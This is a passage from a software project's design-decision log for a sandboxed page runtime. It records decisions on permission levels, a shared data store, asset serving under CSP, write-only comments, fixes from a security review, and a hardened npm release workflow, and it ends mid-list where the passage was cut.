**Why.** "What can this page do?" is answered by reading what it declared, checked against what the
host offers (PRINCIPLE 4 per page, as the config is per kind). The built-ins are the effects a
person sees and answers in the host's UI; declaring them would only add noise to every page with a
link.
**Rejected.**
- Everything declared, links and copy buttons too.
- A declaration in the page (a `<meta>`): the content's word, which could grant itself anything.
- The declaration in the frame's plan: the shell shares the content's realm; the bridge is the wall.
- A page that republishes itself with a new declaration: a page (or what injected it) widening its
  own reach.
**Tested.** `test/runtime.test.ts` (problems, carry/clear/replace and the pin, a mount's check; the
bridge refusing an undeclared capability and 0.6's requests from a declared page before any
handler; data's names); `leak/served/runtime.spec.ts` ("an undeclared capability: null from use,
refused when sent anyway, its handler never asked"; "under the runtime, with no declaration") on
Chromium, WebKit and Firefox. Negative control `runtime-declaration` (the bridge's check taken out)
→ the first case on all three engines.
**Revisit when** a host needs a declaration per version rather than per artifact, or a built-in
grows an effect the person doesn't see.

## P087 · 2026-10-18 · Viewer levels decide each method's audience; the host's access says the level; a refusal is a stable code, at call time · Accepted; amended by P091

**Decision.**
- **Levels** `view < interact < admin < owner` (`VIEWER_LEVELS`): view sees and comments; interact
  uses what the page does (writes its data, asks the agent); admin publishes versions and manages
  assets; owner. Each runtime method declares the least level that may call it, and a floor below
  which a host's config can't set it (`RUNTIME_CAPABILITIES`): reads `view`; `chat.send`,
  `data.call`, `context.set` and db writes `interact`; `artifact.publish` and `assets.delete`
  `admin` (floor admin); `assets.upload` `admin` (floor interact). A config may set a host
  function's methods' levels (`CapabilityConfig.levels`, at or above the floor); a page's
  declaration may raise them, never lower (`methodLevel`).
- **Who says the level**: the host, per request. The host kit's `access(instance, viewer)` returns a
  `Grant` with `level` (and `user: { id, name }`, the person as a page that declares `user` may know
  them: the host's public id, not `Grant.viewer`); `/server`'s `issue` answers it as
  `FrameLocation.viewer`, never in the ticket, the cookie or the page; `httpLocator` and
  `locateServed` carry it (dropped if it doesn't parse) to the display's bridge. An opaque frame, or
  a host without the kit, passes `MountOptions.viewer`; the issue's answer wins where both are.
- **The bridge checks at call time**, after the declaration (P086) and the arguments, before any
  gate or handler: below the method's level is `level` (content: `forbidden`). Without a viewer,
  0.6's host functions run as before (no level is checked: a 0.6 host is unchanged) and the
  runtime's own (`user`, `comments`, `artifact`, `assets`, `db`) are refused (fail closed). The
  handler's context carries the viewer (`CallContext.viewer`) and the page's declaration for that
  capability (`declared`): the app's API checks again, since it is its data's wall
  (`defineRuntimeConformance` runs its handlers past the bridge to see that it does).
- **`user.get()`** answers `{ id, name, level }` from the viewer the host gave, nothing else.
- **Codes.** `REFUSAL_CODES` gains `forbidden` (this person may see it but not do this),
  `conflict` (it moved since it was read, P088) and `too_large` (past a limit); `Refusal` gains
  `undeclared`, `level`, `too-large`. Content gets the code and Porthole's sentence for it (or the
  host's `Refused`), never why beyond it. Amends P080's vocabulary; 0.6's data refusals keep their
  five codes and words.

**Why.** Claude's runtime decides each capability's audience the same way (view < interact < admin <
owner), and the same page runs for every viewer: a level is a property of the person at the call,
not of the page. Carried in the issue's answer, the level is decided when the frame is made, by the
same policy that decides access, without another request; it never needs to reach the content
origin. `forbidden` apart from `not_allowed` lets a page say "ask for access" rather than "not here".
**Rejected.** A level refused at `use`; the level in the ticket or cookie (the content server never
needs it; less to carry); a level the content says; `not_allowed` for a level.
**Tested.** `test/runtime.test.ts` (levels and floors; refused before any handler; no viewer;
`user`); `test/assets.test.ts` (a grant's level in the issue's answer and only with one; never in
the page; the locator drops what doesn't parse); `leak/served/runtime.spec.ts` ("a method above the
viewer's level: forbidden, its handler never asked"). Negative control `runtime-level` (the bridge's
level check taken out) → that case on all three engines.
**Revisit when** a host needs levels per resource rather than per method (then the host's `Refused`
says it, as now), or MCP Apps standardizes a viewer identity for views.

## P088 · 2026-10-18 · State the host keeps: a page publishes itself (`artifact`), and shares data (`db`); amends P023 · Accepted; amended by P091

P023 dropped `readState`/`writeState`: domain mode gives a page real `localStorage`. That is one
person's, in one browser. Task #124's pages need state that people share and the agent reads: a
checklist that is the record, votes, a board. "Revisit when a host needs persisted state for opaque
frames": hosts now need it for every frame, shared. The state stays the host's (PRINCIPLE 8:
Porthole stores nothing); Porthole defines the protocol, checks what crosses the frame, and gates it.

**Decision.**
- **`artifact`** (artifact mode only): `get()` answers the current version (`{ version, number?,
  entry, files: [{ path, size, sha256 }] }`), `publish({ base, files, entry?, label?, note? })` a
  new one: a patch on `base`'s files (text, bytes as base64, `null` removes; the rest kept), at most
  255 files and the config's file limits (`too_large` past them), paths by `filePathProblem`. Admin
  and above (floor admin). The host checks `base` is current and refuses with `Refused("conflict")`
  if it moved; it admits the files as any publish (`admitFiles`). No declaration rides it (P086).
- **`db`**: a document store per artifact. Paths are slash-separated, segments of
  `A-Z a-z 0-9 _ . ~ : @ + -`, a collection odd (1–15), a document even (2–16). Ops: `get`,
  `set`, `update` (a top-level merge), `delete`, `query` (`where` ≤ 10 of `== != < <= > >= in
  array-contains`, `orderBy`, `limit` ≤ 500), `batch` (≤ 50 writes, ≤ 1 MiB, all or none),
  `watch` (`onSnapshot`: a document's snapshot or a collection's `{ docs }`, now and at each
  change, through the host's `changed`, as `subscribeData`'s). Data is plain JSON, ≤ 1 MiB a
  document, ≤ 32 deep. Every write to a document that exists names the version it read
  (`ifVersion`; `0`: must not exist), and `update` needs one that exists; a mismatch is `conflict`.
  Snapshots: `{ path, id, exists, version, data? }`, `version` counting writes from 1.
- **Who reaches what** (`dbAccess`, applied by the bridge and again by the host): `data/users/<id>`
  is that person's (`me`, resolved by Porthole to the viewer's id from the host); any other path
  under `data`, or another person's, is refused at every level (`forbidden`); a viewer with no id
  has none. The page's `db.rules` (by top-level collection or `*`: `{ read?, write? }` levels) raise
  the defaults (read view, write interact).
- Hosts implement both behind their own API (Ferry's server, raft-artifacts' Worker), which the
  handlers call as the viewer; `defineRuntimeConformance` checks versions, conflicts, batches,
  watches, the per-user data and the rules, past the bridge too.

**Why.** Claude's runtime has the same two (`artifact` republishes itself, `db` with `if_version`,
`data/users/<id>` and `as_level` rules); an agent reads and writes the same rows through its tools,
so the shapes are the platform's, not a page's. Versions on every write make concurrent viewers
safe without locks; per-user data resolved by the host's id, never the content's word, keeps one
person's prefs from another.
**Rejected.** P023's key-value `readState`/`writeState` (no versions, no sharing rules); storage in
Porthole; rules evaluated only in the content (its word) or only in the bridge (the app's API is
reachable by the viewer directly); a CRDT or a live room (later: `room`, broadcast and presence).
**Tested.** `test/runtime.test.ts` (shapes, limits, `me`, another's data, rules, data with no id;
the reference services against the conformance cases, and a lax host failing every db case);
`leak/served/runtime.spec.ts` (db end to end with a conflict and a watch hearing another person's
write; a page publishing itself, a stale base a conflict; "a person's own data is theirs"). Negative
control `db-private` (the owner check taken out of `dbAccess`) → that case on all three engines.
**Revisit when** a host needs transactions across documents beyond a batch, field-level deletes, or
live presence (a `room` capability).

## P089 · 2026-10-18 · An artifact's asset library at `/_blob/<id>` on its own origin; scripts and styles from it only where uploads are the admins' · Accepted; amended by P091, P103

Amends P022 and P082 (a page's CSP gains a source on its own origin) and P050 (a running page's own
loads of its assets skip the host's per-request check).

**Decision.**
- **The store** is the host's (`ServerOptions.assets`, `createContentHost({ assets })`):
  `get(id) → { scope, name, size, sha256, read() } | null`. Ids are the host's: 32 lowercase hex
  characters made at random (`ASSET_ID`). `/server` serves `/_blob/<id>` only on the origin of the
  asset's own `scope` (another origin: 404), outside every version (P081 kept the path free).
- **Who gets it** (as P091 made it): a request carrying an access to the asset's own artifact (a
  session cookie, or a framed set's sealed files' address as its `Referer`; or the frame's own
  address for it, `assets.url(id)`), which the host's check then decides. Anything else is a plain
  401; never an entry (an asset is no address to sign in for). The first cut took a same-origin
  `Sec-Fetch-Site` alone, which anyone outside a browser can send.
- **How it is served**: typed by Porthole's table by its name (never the uploader's type, never
  sniffed); never as a page (a name typed HTML goes as `application/octet-stream`, a download);
  `default-src 'none'; sandbox` (an SVG or XML opened on its own runs nothing), `nosniff`,
  `Cross-Origin-Resource-Policy: same-origin`, `private, max-age=31536000, immutable` (an id never
  names other bytes), its sha256 the ETag, one range.
- **The page's CSP** (`assetCspDirectives`), where its config declares `assets`: `<origin>/_blob/`
  (the page's own origin, exact) in `img-src`, `media-src`, `font-src` and `connect-src`, always; in
  `script-src` and `style-src` only where `assets.upload` is admin or above (`assetCodeRuns`):
  people who may publish the page's code may add code. Never `'self'`.
- **The capability** (`assets`, artifact mode, domain isolation): `list()` (view), `upload(file)`
  (admin; a host may let people who interact, floor interact), `delete(id)` (admin, floor admin).
  An upload's name must be one Porthole's table types and not a page; at most `maxFileBytes`.
  `upload` answers `{ id, url: "/_blob/<id>", name, type, size }`.

**Threats it re-opens, bounded.**
- Content loads from its own origin outside its version's path: only `/_blob/`, its artifact's own
  library, the same trust domain as its versions (P082).
- Files someone who interacts uploaded are shown to every viewer: images, media, fonts and data
  only, never as code (no `script-src`/`style-src` then) and never as a page; an SVG shown as an
  image runs nothing, opened on its own runs nothing (its CSP).
- (The first cut's: a running page's own loads skipped the host's check, and a forged
  `Sec-Fetch-Site` reached any asset by id. P091 closed it: every load carries an access and gets
  the host's check, revalidated each time; by id alone only in bearer mode, the host's opt-in.)
- `connect-src` lets a page read its assets' bytes: data it could show anyway.

**Why.** Large or binary media that outlives versions, and that viewers add through the page, needs
a stable address any version can use; Claude's content origin serves `/_blob/<id>` outside
`/_f/<version>/` the same way (measured, task #124 §1.4). A frame has no cookie (P083), and a stored
asset address can't carry a session, so the page's own origin is the credential.
**Rejected.** Serving assets under the frame's sealed path (a page stores `/_blob/<id>` in its data
and HTML, where a sealed address would be a session leaked into a record); `'self'`; capability
URLs with no session for navigations; the uploader's type; HTML assets; scripts from the library
whoever uploads.
**Measured** (Playwright 1.63, `leak/served/runtime.spec.ts`): an upload from the page is served and
loads in its frame, and a file set's page loads the library in its frame, on Chromium, WebKit and
Firefox (each sends `Sec-Fetch-Site` for `*.localhost`); a script asset runs where uploads are the
admins' and not where people who interact upload; an SVG asset opened on a tab with the artifact's
session runs nothing. Negative controls: `blob-script` (the harness opens scripts and styles to the
library whoever uploads) → "its scripts run only where uploads are the admins'"; `blob-inert` (the
harness drops an asset's CSP) → "an asset opened on its own runs nothing"; on all three engines.
**Tested.** `test/assets.test.ts` (served to its own origin's loads, inert, typed, ranges; 404 on
another scope's origin or a malformed id; never a page; 401 without a session, never an entry; a
tab's session with the host's check; the page's CSP with and without uploads open; nothing without a
store); `test/runtime.test.ts` (the CSP sources; upload limits and names).
**Revisit when** an engine stops sending Fetch Metadata to a content origin, the content domain joins
the public suffix list (CORP becomes defense in depth), or a host needs assets shared across
artifacts (`copy_from`: a new id in the destination).

## P090 · 2026-10-18 · Comments from the page: the host's composer at the page's anchor, write-only · Accepted; amended by P091, P108, P109

**Decision.** `comments` is a built-in (P086) host function served by a handler: `open({ name,
label?, quote? })` (a name the page chose, ≤ 256 characters, `slide-3`, `refs/a.md#L12`; a label ≤
200; the quoted text ≤ 2,000), from a click (`user-activation`, 30 a minute), at view level. The
host opens its own composer at that anchor (a custom anchor, task #124 §9, beside P053's quote and
element anchors) and the person writes and posts there. Content hears whether the composer opened:
the bridge answers `true` only for a handler's `true`, whatever else it returned. There is no method
that reads a thread.
**Why.** Threads hold other people's words: a page that could read them could carry them out (into
its data, to the agent) or answer as someone. Reading and replying is the agent's, through the host's
tools (Claude's `ArtifactComments`), and the person's, in the host's UI.
**Rejected.** A `list` or `on` method; the page posting a comment itself (a comment is a person's
word, written by them); comments only through annotations (P053's anchors are the host's to drive).
**Tested.** `test/runtime.test.ts` (a handler that answers a thread: content hears `false`; a
malformed anchor refused); `leak/served/runtime.spec.ts` ("comments are write-only": the namespace
has `open` only, a raw `comments.list` is refused, the composer opens from a click and content hears
only that). Negative control `comments-result` (the bridge passes the handler's answer on) → that
case on all three engines.
**Revisit when** a page needs to show its comment counts (then a count, through the host, never the
words).

## P091 · 2026-10-18 · The security review of 0.7.0's first cut: what each finding changed · Accepted; amended by P094

Amends P083 (a framed set's pages that may load assets send their own origin a `Referer`), P085,
P086, P087, P088, P089 (assets need an access) and P090. No high finding; every one is fixed
before the release, each with its regression (`test/runtime-review.test.ts`, `test/assets.test.ts`,
`leak/served/runtime.spec.ts`).

**Decision**, by finding:
1. **Assets need an access, then the host's check** (was: a same-origin claim alone, which `curl`
   can send). `/_blob/<id>` is served for a request that carries an access to an artifact of the
   origin: a session cookie (tabs; a single page's frame where the engine keeps cookies), or a
   framed set's sealed files' address (P083) as its `Referer`. A framed set's pages, and its
   files, now say `Referrer-Policy: same-origin` (header and the shell's `<meta>`) where the
   config serves assets: the address goes to the page's own origin only, which already sees it in
   every file request. Measured: WebKit sends a cross-site frame's same-origin requests only the
   origin, so every page also has `assets.url(id)`, the address that loads an asset in this page
   now: `<sealed base>__porthole/blob/<id>` in a frame (the access in the path, as P083's files),
   `/_blob/<id>` elsewhere; never stored (the manual and the `.d.ts` say so). The store is asked
   with the access (`AssetStore.get(id, access)`), an asset names its artifact
   (`StoredAsset.artifact`) and is served only to an access for that artifact (a session for B no
   longer opens A's asset on a shared scope), after the host's check; `private, no-cache` with its
   sha256 ETag, so a removal or a revocation holds at the next load. By id alone only in bearer
   mode, an explicit opt-in (`AssetStore.bearer`). Only `/_blob/` and 32 hex characters is an
   asset; any other path there is a clean address, as in 0.6.
2. **db checks are linear and bounded, cheap ones first**: no object reached twice (structured
   clone keeps shared references: 31 objects were 2^31 nodes), a node budget (100,000 a document,
   one for a whole batch), a `where` operand's 1,000 nodes and 16 KiB; and for the runtime's own
   host functions the method's level and the host function's rate come before their arguments are
   read (`precheck`).
3. **Gates per method** (`RuntimeMethod.gates`, `CapabilityConfig.methodGates`, `callGates`): what
   changes the artifact for everyone, `artifact.publish` and `assets.delete`, needs a gesture and a
   confirmation by default; `assets.upload` a confirmation where uploaded code may run. The shell
   refuses those methods without a gesture (`ShellPlan.methodActivation`), the React dialog words
   them, and the manual says so per method, with "show rows with textContent, never innerHTML".
4. **A batch is its writes, a watch its read**: a batch needs the highest level of its writes'
   methods, a watch that of `get` (a document) or `query` (a collection).
5. **db never tells a page the viewer's id**: the bridge says `data/users/me` for every path in the
   viewer's own tree, in answers and in watches (`withMe`).
6. **No viewer is never a way past a level**: under a runtime, a display without a viewer is
   refused anything above view; a viewer that doesn't parse is the host's error (`locateServed`,
   `httpLocator`, a mount), never no viewer.
7. **Rules are the page's own names**: `Object.hasOwn` in `dbAccess`, and a checked declaration is
   copied into objects without a prototype (a collection named `constructor` is no rule).
8. **A new page follows nothing the last one did**: another page of the set (P084) or a repeat
   handshake ends the frame's watches and live subscriptions; the shell's watch ids are random.
9. **What an upload may become**: where people who interact upload, code-typed names (scripts,
   stylesheets, WebAssembly) are refused; an upload is `trusted` only when an admin made it where
   uploaded code may run (the bridge sets it, the store keeps it), and a code-typed asset is
   served as code only when trusted and the artifact's config still lets uploaded code run;
   anything else goes as a download, whatever the CSP opens. The manual no longer says "never run".
10. **Under a runtime a mount says what its page declared**: `MountOptions.declaration` is
    required; `null` is the host's word for a page published before 0.7 (0.6's surface). A
    declaration without a runtime is an error. `checkPage({ declaration })` takes one too.
11. **The low ones**: a viewer's id is one db path segment, never `me`; a prefix in `data`'s names
    vouches for no name with a dot segment, an escape or a backslash; a published `__proto__` path
    is a path (objects without a prototype); `__proto__`, `constructor` and `prototype` are no
    document fields; a batch names each path once; a store under `data` folds no case; the
    reference store holds every write to an existing document to its version, checks a batch in
    order, caps a collection watch as a query, and checks and admits a merged version.
12. **Back compatibility**: `capabilities` is a built-in guide topic only under a runtime (a 0.6
    config's own topic of that name stays its own).
- Also: a version is shown with what it and the artifact both declare
  (`intersectDeclarations(version's, current)`: hosts store a declaration per version);
  `porthole.use` resolves null at once where the frame's ancestor isn't one of its hosts, waits for
  the handshake 3 s at most, and takes a late offer for the calls after it; `pseudonymFor(secret,
  artifact, person)` gives a person an id per artifact; `defineRuntimeConformance({ api })` runs
  the past-the-bridge cases against the app's own API with a forged context (a viewer claiming to
  be the owner, no rules), and the docs say never to trust `context.viewer` or `context.declared`
  for what data allows.
- **Harness**: a control whose text is gone stops the run before anything is served
  (`checkWeakenings`), the harness's response controls compose, `blob-trusted` is new (an
  untrusted asset served as the script its name says), and `scripts/controls.ts`
  (`pnpm --filter @botiverse/porthole test:controls`, a CI job per engine) runs each control and
  requires it to fail exactly its probes on every engine, and nothing else.

**Threat it re-opens.** A framed set's pages tell their own origin their sealed address in
`Referer` (P083 sent none): only to that origin, the content server that served it (it sees the
address in every file request already); nothing goes to another origin (`same-origin`), and pages
whose config serves no assets still send none.
**Why.** Each finding was a way past a wall the entries above claimed: a forgeable header in place
of an access, a validation step that cost exponential time on the host's main thread, levels a
batch or a missing viewer skipped, an id leaked through paths, a prototype's names read as rules,
a page's updates heard by the next page, code a viewer uploaded made runnable by a later config.
**Rejected.**
- A partitioned cookie for `/_blob/`: WebKit keeps none in a cross-site frame (P025).
- Rewriting `/_blob/` addresses in the page (the shell or the server): CSS, scripts and markup
  build them in more ways than a rewrite can see; `assets.url` is one call that always works.
- Serving assets under the sealed address only: a page's stored HTML and data name `/_blob/<id>`,
  which tabs and most frames load as they are.
- `user-activation` on uploads: a file picker's change event isn't a gesture in every engine.
**Revisit when** WebKit sends a cross-site frame's same-origin requests their full `Referer`, or
keeps partitioned cookies there (then `/_blob/<id>` loads everywhere and `assets.url` is a
convenience); or a host needs per-collection levels beyond a batch's.

## P097 · 2026-10-19 · A release is a commit of main that passed all of CI; the open-source materials · Accepted; amended by P146

The 2026-10-19 audit's V03 and its licenses-and-materials findings (baseline 264b12fa). Before,
a pushed `v*` tag published from one job that ran `check`, the build and the Chromium bundle test,
holding the npm id-token throughout, whatever ci.yml (three engines' loopback and negative
controls, prod-shape, the examples) said about the same commit, or before it said anything. Each
change has its regression in `test/release.test.ts` (the workflows) or `test/notices.test.ts`
(the materials); both failed before (8 of 10, and the module missing).

**Decision**, by finding:
1. **A release waits for ci.yml on the same commit, every job of it** (V03). release.yml's `gate`
   job, before anything is built, lets a release through only for a commit on main (`compare`
   against `git/ref/heads/main`'s commit says `identical` or `behind`: not a branch's commit, not a
   tag named `main`) whose newest ci.yml run on `main`, started by a push or by hand
   (`workflow_dispatch`: `stamp workflow run ci.yml --repo botiverse/porthole` re-runs one that
   flaked, or runs a commit that has none; an agent can't re-run a push's run through Stamp), never
   a pull request's, completed with success with each job named in `REQUIRED_CI_JOBS` passed in its
   latest attempt (a job made conditional, skipped or dropped would leave a run that passes without
   it). A pending run is waited for (`CI_WAIT_MINUTES`, 150: the test holds it 30 above ci.yml's
   slowest job, and every job of both workflows has a timeout); no run after ten minutes says to
   start one; anything else stops the release. ci.yml runs on pushes to branches only (`branches:
   ["**"]`): a tag's run names the tag as its branch (run 39104402120's `head_branch` is `v0.7.0`),
   and a release tag's commit has had main's run. Every API call in the gate, tag and release jobs
   is an assignment or a command of its own under `set -euo pipefail`, never inside a test, so an
   API error stops the job instead of reading as "no tag" (Ferry's review found that fail-open).
   `REQUIRED_CI_JOBS` is the one list of ci.yml's jobs; the test derives ci.yml's job names as
   GitHub makes them (a matrix's combinations, `exclude`, `include`, names with `${{ matrix.* }}`)
   and requires the two equal, so a job added, renamed or dropped there fails a test. ci.yml's jobs
   are none conditional or allowed to fail. Both triggers go through the gate: `stamp workflow run
   release.yml --repo botiverse/porthole -f version=X.Y.Z` from main (as OAR's release: refused
   from another ref or for a tag that exists), and a pushed `v*` tag, as before. `build` refuses a
   version whose CHANGELOG.md has no `## X.Y.Z` heading (line ends stripped) or an empty section,
   before anything is published. After `publish`, a dispatched release's `tag` job creates the tag
   (idempotent: a tag already on the commit passes, one on another commit stops it), and `release`
   makes the GitHub release from that section, as Ferry's (D185) and OAR's releases: a publish that
   fails leaves no tag, so a fresh dispatch can try again.
   `test/release-scripts.test.ts` runs the gate's, build's section check, tag's, publish's and
   release's scripts against a simulated API (a fake `gh` through the real `jq`): a dispatch run
   accepted, a pull request's ignored, the newest taken, a commit off main refused, an API error in
   each lookup exiting 1, CRLF notes, a heading that isn't exact.
2. **Only the job that publishes can mint the id-token, and it runs no project code.** `build`
   (contents: read) installs, checks, builds, runs the bundle test and `pnpm pack`s (publishConfig
   applied, as `pnpm publish` applied it); `publish` (contents: read, id-token: write) downloads
   that tarball, checks it is `@botiverse/porthole` at the tag's version, and runs `pnpm publish
   <tarball>` with `--tag next` for a prerelease (a version with a `-`; its GitHub release is
   marked one), `--tag latest` otherwise: pnpm 11 sends a tarball through the same publish and
   OIDC path as a directory (`publishPackedPkg`), so npm's trusted-publisher setting, which names
   release.yml, still matches; the publish stays in this file. Its checkout is `/package.json`
   alone (sparse, for pnpm's version): pnpm loads a checkout's `.pnpmfile.cjs` (measured: `pnpm
   publish <tarball>` in a workspace ran one) and pnpm-workspace.yaml's `configDependencies` for
   any command; neither is checked out, and the publish passes `--config.ignore-pnpmfile=true`
   (`pnpm publish` refuses `--ignore-pnpmfile` as an unknown option; the config key stops the
   pnpmfile, measured). `tag` and `release` (contents: write), after it, check nothing out and
   use the API only. The workflows' token is `contents: read` unless a job says otherwise; no dependency cache
   in a release (what it installs comes from the lockfile alone).
- **What the gate doesn't stop.** It is in the file it guards: anyone who can push a branch can
  dispatch that branch's release.yml (`--ref <branch>`) or push a `v*` tag on a branch's commit,
  and that commit's copy runs, without this gate if it says so; npm's trusted-publisher setting,
  with no environment named, accepts that job's id-token. Until the admin settings below are on,
  the gate stops mistakes (a red or pending CI, a commit off main, a stale tag), not someone with
  push access. The fix is a `release` environment that only `main` and `v*` tags may deploy to,
  named on the publish job and in npm's setting, and the `v*` tag ruleset. `environment: release`
  is not on the publish job yet: GitHub creates a missing environment on first use (in a private
  repository only on GitHub Team or Pro; Free configures environments for public ones only,
  docs.github.com "Managing environments for deployment"), npm's documentation says the field is
  optional but not what it does with a token whose environment it doesn't name, and a guide
  (uncited) says npm then refuses it ("environment claim mismatch"); unverifiable without a
  publish, and an environment without its rules adds nothing. So the three go on together, by an
  admin: the environment with its rules, the line on the job, and the name in npm's setting.
3. **Actions are reviewed commits.** Every `uses:` is a full commit SHA with its release in a
   comment: the commits the floating `v4` tags named on 2026-10-19, which CI had been running
   (checkout 4.4.0, setup-node 4.4.0, upload-artifact 4.6.2, download-artifact 4.3.0,
   pnpm/action-setup 4.3.0), checked against the release tags. Every checkout is
   `persist-credentials: false`, so no job's later steps find the token in `.git/config`.
4. **Third-party notices.** The package ships Chart.js and D3 (P079) and each one's license, but
   their files bundle more: `@kurkle/color` (in Chart.js), and in D3 its thirty modules,
   `internmap`, `delaunator` and `robust-predicates`, with GeographicLib's notice in d3-geo,
   Robert Penner's in d3-ease and ColorBrewer's in d3-scale-chromatic. `scripts/notices.ts`
   writes `packages/porthole/THIRD_PARTY_NOTICES.md` from the installed packages (each library's
   dependency tree, less what its file doesn't bundle: d3-dsv's command-line tools'
   dependencies), license texts verbatim; the test runs it as `--check`, and the package's `files`
   ship it. The leak suite's committed Vite build (`leak/fixtures/vite-react/out`, never in the
   package) bundles React, ReactDOM 18.3.1 and Scheduler 0.23.2 with their license comments
   stripped: `THIRD_PARTY_NOTICES.md` beside it carries their MIT text, and Vite's and rolldown's
   for the preload polyfill and module runtime the build adds; the test holds it to the fixture's
   `package.json` and the bundle's React version.
5. **The license in the package.** `npm pack` takes LICENSE only from the package's own directory
   (pnpm copies the root's when there is none, which is how 0.7.0 had it): `packages/porthole/LICENSE`
   is the root's, byte for byte (tested).
6. **SECURITY.md**: private reports through GitHub's private vulnerability reporting, never a
   public issue (the channel, said plainly); fixes in the latest release only (pre-1.0, no
   backports); an acknowledgement aimed at within three business days, the failing test first, an advisory and credit; the scope, and the boundaries
   decisions accept (P047's same-site siblings, P083's sealed address as a bearer credential,
   P079's fallback without the Navigation API). Both READMEs point to it.
7. **README and npm metadata**: the status says what is true (pre-1.0, on npm, phase 1's core
   milestones done, CI on three engines), not "Private. Phase 1 in progress"; the package names its
   `repository` (with `directory`, which npm's provenance checks once the repository is public),
   `bugs` and `homepage`.
8. **Dev-dependency advisories**: `pnpm audit --registry https://registry.npmjs.org` found 18 (6
   high, 9 moderate, 3 low; `--prod` 0), all in test tooling: undici 7.28.0 and sharp 0.35.2
   through miniflare, @modelcontextprotocol/client 2.0.0 through the ext-apps example servers. The
   newest releases upstream still pin them (miniflare 4.20260730.0 is its last 4.x; the example
   servers 2.0.3 pin the SDK 2.0.0), so pnpm-workspace.yaml overrides them, each line until its
   upstream ships the fix: undici 7.29.1 and sharp 0.35.5 under miniflare (what its 5.x betas
   pin), and the SDK's client, server and core together at 2.3.1 (they pin one another exactly).
   After: 0 and 0. `yaml` 2.9.1 is a new devDependency, for the workflow test.
- **Not in the repository** (an admin's settings; none applied here): a ruleset on `main`
  (pull requests only, ci.yml's jobs as required checks, no force push or deletion); a ruleset
  on `v*` tags (no update or deletion; creation restricted, and the GitHub Actions integration (actor
  15368) on its bypass list, which GitHub allows in an organization's repository, as botiverse's
  is: without it the `tag` job's GITHUB_TOKEN is refused after npm has published the version, and a
  person then finishes the release by re-running the failed jobs, since an agent can't through
  Stamp and a fresh dispatch fails at the publish); a `release` environment with a required reviewer and deployments from
  `main` and `v*` only, then `environment: release` on the publish job and the same environment in
  npm's trusted-publisher setting, the three at once (npm then accepts no other job's token); on npm, "require two-factor
  authentication and disallow tokens" for the package; secret scanning with push protection;
  Dependabot alerts and security updates (and, if wanted, a `.github/dependabot.yml` for
  `github-actions`, which bumps pinned SHAs with their comments); private vulnerability reporting
  (SECURITY.md's form 404s until it is on); Actions: the workflow token read-only by default, no
  pull request creation or approval by Actions, only GitHub's and pnpm's Actions allowed, SHA
  pinning required, approval for outside contributors' workflows; code scanning (CodeQL) once
  public. The audit's scope notes stand: unreachable objects, other refs, LFS, issue and Actions
  logs and earlier npm tarballs weren't scanned for secrets before the repository opens.

**Threat it re-opens.** None: each change narrows what a release can publish or who can mint the
token. A release now waits on ci.yml; a flaky job blocks it until it is re-run (`stamp workflow
run ci.yml`), and a tag on a commit off main no longer publishes. If the version is published and
tagging then fails, a person re-runs the failed jobs (`tag` and `release` are idempotent).
**Why.** The audit's V03: a release could publish while the commit's security suites were
pending or red; the id-token sat in a job running every dependency's install scripts and the test
suite; tags of Actions can move. And the open-source checklist: notices the licenses require for
what the repository and the package redistribute, a private channel for reports, metadata npm
and readers look for.
**Rejected.**
- `workflow_run` on ci.yml's completion: it runs the workflow file from the default branch, not
  the released commit, and needs its own filtering of branches and events; the gate reads the same
  API and keeps the publish where npm's setting expects it.
- ci.yml calling the release (one workflow, `needs:`): npm's trusted-publisher setting names the
  workflow file that publishes, so the publish would move into ci.yml, which runs on every push.
- `npm publish <tarball>` in the publish job: npm's own OIDC path would also work, but pnpm's is
  what published 0.7.0 (its npm user is `npm-oidc-no-reply@github.com`) and needs no change of
  tool.
- The run's conclusion alone: a skipped or dropped job leaves a run that passed.
- Upgrading to miniflare 5 (a beta of a new major) or to the newest Action majors (checkout 7,
  setup-node 7, upload-artifact 7, download-artifact 8, action-setup 6): each is a change of
  behavior to verify on its own, not a fix.
- Rebuilding the fixture with its license comments kept: a new build is new test data for the
  leak suite; a notice beside the committed build covers it.
**Revisit when** a stable miniflare pins undici ≥ 7.29.1 and sharp ≥ 0.35.5, or the example
servers pin the MCP SDK ≥ 2.2.0 (drop that override); when the admin creates the `release`
environment (add it to the publish job and npm's setting together); when ci.yml gains, renames or
drops a job (REQUIRED_CI_JOBS follows; the test says so); or when a vendored library or the
fixture changes (rerun `node scripts/notices.ts`, update the fixture's notices).

## P093 · 2026-10-19 · A version within the current declaration: each side's rules as `dbAccess` reads them, in any case, in objects without a prototype · Accepted

Amends P086, P088 (rules hold for a collection's name in any case) and P091 ("a version is shown
with what it and the artifact both declare"). The 2026-10-19 audit (baseline 264b12fa), S02
(high): `intersectDeclarations` merged `db.rules` name by name, comparing only the names both
wrote, while `dbAccess` puts a collection under its own rule object, else under `*`. A version's
`public: { read: view, write: interact }` within the current `"*": { read: owner, write: owner }`
kept the version's `public`, so a viewer at `view` read `public/item`, which the current
declaration refuses. The same merge wrote into a plain `{}`: a collection named `__proto__` (a
legal segment) set the output's prototype instead of being a rule, and fell to `*` or the
contract's levels. The independent review of the first cut added findings 5 to 9. Regressions:
`test/declaration-intersection.test.ts`, and a `defineRuntimeConformance` case.

**Decision**, by finding:
1. **Each side as `dbAccess` reads it.** For each name either side's rules give, and `*`, the
   output's rule is the stricter (read and write each) of the rule each side puts that name
   under: its own rule object if it names it, else its `*`, whole; never field by field (a side's
   `public: {}` is the contract's levels, whatever its `*` says). A name neither gives falls to
   the output's `*`, the stricter of both `*`s. So the output allows each level exactly what both
   sides allow it. One lookup, `dbRuleOf` (db.ts), serves `dbAccess` and the intersection, and one
   level function, `dbRuleLevel`, serves `dbAccess` and the pruning in 5, so they can't drift.
2. **No prototypes.** Every object the intersection makes (capabilities, each capability, levels,
   rules, each rule) is without a prototype, and its lists are copies. `declareCapabilities`
   returns its own copy as `checkDeclaration` has since P091, both for what it is given and for
   a stored declaration it carries forward. `methodLevel` reads a page's levels by its own names
   only. The rest of the runtime was checked for the pattern: the other keyed writes take names
   from the config or from a fixed list.
3. **A side that isn't a declaration is a problem.** `higher` with a level that isn't one returns
   the other, so a malformed stricter side would loosen the result in silence. Either side whose
   shape is wrong (a level that isn't one, a rule that isn't an object, a name with `*` inside,
   an unknown or built-in capability, a runtime Porthole doesn't serve) is refused, as the mount
   refuses it, by `declarationProblems`' own shape checks (`configProblems`), without the offer:
   the intersection has no config, and the mount checks the result against the config.
4. **The acceptance is a property.** Over every pair of declarations built from `*` and one
   collection (each absent, `{}`, or one of six rules); 1,500 seeded random pairs (rules on `*`,
